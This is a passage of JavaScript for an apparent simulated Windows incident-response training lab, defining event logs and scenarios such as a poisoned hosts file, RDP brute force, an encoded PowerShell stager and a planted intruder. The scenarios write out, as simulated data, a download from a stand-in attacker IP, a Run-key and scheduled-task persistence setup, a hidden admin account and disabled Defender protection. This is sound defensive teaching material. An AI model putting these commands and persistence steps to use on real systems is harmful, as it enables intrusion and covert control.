    e('Security', 4624, 'Microsoft-Windows-Security-Auditing', 'Information', 'An account was successfully logged on. Account Name: learner Logon Type: 2 Source Network Address: 127.0.0.1', 181); e('Security', 4672, 'Microsoft-Windows-Security-Auditing', 'Information', 'Special privileges assigned to new logon. Account Name: SYSTEM', 182); e('Security', 4625, 'Microsoft-Windows-Security-Auditing', 'Information', 'An account failed to log on. Account Name: learner Logon Type: 2 Failure Reason: Unknown user name or bad password.', 183); e('Security', 4634, 'Microsoft-Windows-Security-Auditing', 'Information', 'An account was logged off. Account Name: learner', 1500);
    e('Microsoft-Windows-PowerShell/Operational', 4104, 'Microsoft-Windows-PowerShell', 'Verbose', 'Creating Scriptblock text (1 of 1): Get-ChildItem $env:TEMP | Measure-Object', 700);
  }
  event(log, id, src, lvl, msg, minsAgo = 0) { this.events.push({ log, id, src, lvl, msg, t: new Date(now() - minsAgo * MIN) }); }
  kill(p) { this.procs = this.procs.filter(x => x !== p); this.tcp = this.tcp.filter(c => c.pid !== p.id); }
  logon(kind) { this.admin = kind; }
}

// Mission set-ups: each one takes a fresh machine and breaks it in a specific way.
export const scenarios = {
  none() {},
  disk(w) {
    w.put('C:\\Users\\learner\\AppData\\Local\\Temp\\render-cache.tmp', 'x', { size: 21474836480, age: 12 });
    w.put('C:\\Users\\learner\\Videos\\screen-recording.mp4', 'x', { size: 3435973836, age: 3 });
  },
  service(w) {
    const s = w.services.find(x => x.n === 'Spooler'); s.st = 'Stopped'; s.start = 'Disabled'; w.procs = w.procs.filter(p => p.n !== 'spoolsv');
    w.event('System', 7040, 'Service Control Manager', 'Information', 'The start type of the Print Spooler service was changed from auto start to disabled.', 55);
    w.event('System', 7036, 'Service Control Manager', 'Information', 'The Print Spooler service entered the stopped state.', 54);
  },
  dns(w) {
    const h = w.find('C:\\Windows\\System32\\drivers\\etc\\hosts'); h.c += '10.66.66.6 github.com\n10.66.66.6 www.microsoft.com\n'; h.m = new Date(now() - HR);
  },
  brute(w) {
    for (let i = 0; i < 26; i++) w.event('Security', 4625, 'Microsoft-Windows-Security-Auditing', 'Information', `An account failed to log on. Account Name: ${['admin', 'administrator', 'learner', 'backup'][i % 4]} Logon Type: 10 Source Network Address: 203.0.113.66`, 95 - i);
    w.event('Security', 4624, 'Microsoft-Windows-Security-Auditing', 'Information', 'An account was successfully logged on. Account Name: learner Logon Type: 10 Source Network Address: 203.0.113.66', 68);
    w.fw.Public = false; w.rules.find(r => r.port === 3389).on = true; w.key('HKLM:\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server', { fDenyTSConnections: 0 }); const s = w.services.find(x => x.n === 'TermService'); s.st = 'Running'; s.pid = 1720; w.tcp.push({ la: '0.0.0.0', lp: 3389, ra: '0.0.0.0', rp: 0, st: 'Listen', pid: 1720 });
  },
  encoded(w) {
    const cmd = "Invoke-WebRequest http://203.0.113.66/stage2.ps1 -OutFile $env:TEMP\\s2.ps1 # flag{base64-is-not-encryption}";
    const b64 = btoa([...cmd].map(c => c + '\0').join(''));
    w.put('C:\\Lab\\evidence\\suspicious.txt', b64 + '\n', { age: 0 }); w.put('C:\\Lab\\evidence\\readme.txt', 'Recovered from a powershell.exe -EncodedCommand command line.\n-EncodedCommand takes Base64 of UTF-16LE text ("Unicode" in .NET).\n', { age: 0 });
    w.event('Security', 4688, 'Microsoft-Windows-Security-Auditing', 'Information', `A new process has been created. New Process Name: powershell.exe Creator Process Name: WINWORD.EXE Process Command Line: powershell.exe -nop -w hidden -enc ${b64.slice(0, 40)}...`, 40);
  },
  ads(w) {
    w.put('C:\\Lab\\vault\\readme.txt', 'Nothing to see here. Or is there?\nNTFS files can have more than one data stream.\n', { age: 1, ads: { secret: 'flag{streams-run-deep}\n' } });
    w.put('C:\\Lab\\vault\\.cache', 'decoy\n', { age: 1, h: true }); w.put('C:\\Lab\\vault\\photo.jpg', 'JFIF', { size: 120331 });
  },
  intruder(w) {
    const X = 'C:\\Users\\Public\\Libraries\\svch0st.exe';
    w.put(X, 'MZ evil', { size: 73802, age: 0, h: true, sig: 'NotSigned', ads: { 'Zone.Identifier': '[ZoneTransfer]\nZoneId=3\nHostUrl=http://203.0.113.66/svch0st.exe' } });
    w.procs.push({ id: 6666, n: 'svch0st', par: 5204, ws: 9.4 * 1048576, cpu: 38.2, path: X, user: 'learner', cl: X + ' -c 203.0.113.66 -p 4444', start: new Date(now() - 50 * MIN) });
    w.tcp.push({ la: '192.168.1.42', lp: 51999, ra: '203.0.113.66', rp: 4444, st: 'Established', pid: 6666 });
    w.key('HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run', { WindowsUpdater: X + ' -c 203.0.113.66 -p 4444' });
    w.tasks.push({ n: 'EdgeSyncHelper', path: '\\Microsoft\\Windows\\UpdateCheck\\', st: 'Ready', exe: 'powershell.exe', args: `-nop -w hidden -c Start-Process ${X}`, user: 'SYSTEM', trig: 'AtLogon' });
    w.users.push({ n: 'svc_support', on: true, rid: 1007, desc: 'Remote support', last: now() - 45 * MIN }); w.groups.find(g => g.n === 'Administrators').m.push('svc_support'); w.groups.find(g => g.n === 'Users').m.push('svc_support');
    w.mp.excl.push('C:\\Users\\Public'); w.mp.rt = false;
    const A = 'Microsoft-Windows-Security-Auditing';
    w.event('Security', 4688, A, 'Information', `A new process has been created. New Process Name: ${X} Creator Process Name: C:\\Windows\\explorer.exe`, 50); w.event('Security', 4720, A, 'Information', 'A user account was created. New Account Name: svc_support Subject Account Name: learner', 47); w.event('Security', 4732, A, 'Information', 'A member was added to a security-enabled local group. Member: svc_support Group Name: Administrators', 47); w.event('Security', 4698, A, 'Information', 'A scheduled task was created. Task Name: \\Microsoft\\Windows\\UpdateCheck\\EdgeSyncHelper', 46);
    w.event('Microsoft-Windows-Windows Defender/Operational', 5001, 'Microsoft-Windows-Windows Defender', 'Warning', 'Microsoft Defender Antivirus Real-time Protection scanning for malware and other potentially unwanted software was disabled.', 48);
  },
  harden(w) {
    w.fw.Public = false; w.features.SMB1Protocol = 'Enabled'; const g = w.users.find(u => u.n === 'Guest'); g.on = true; const r = w.services.find(s => s.n === 'RemoteRegistry'); r.st = 'Running'; r.start = 'Automatic'; r.pid = 2012; w.mp.pua = 0; w.key('HKLM:\\SYSTEM\\CurrentControlSet\\Control\\Lsa', { RunAsPPL: 0 });
  },
  corrupt(w) { w.corrupt = true; w.event('System', 7023, 'Service Control Manager', 'Error', 'The Windows Search service terminated with the following error: The specified module could not be found.', 20); const s = w.services.find(x => x.n === 'WSearch'); s.st = 'Stopped'; },
};
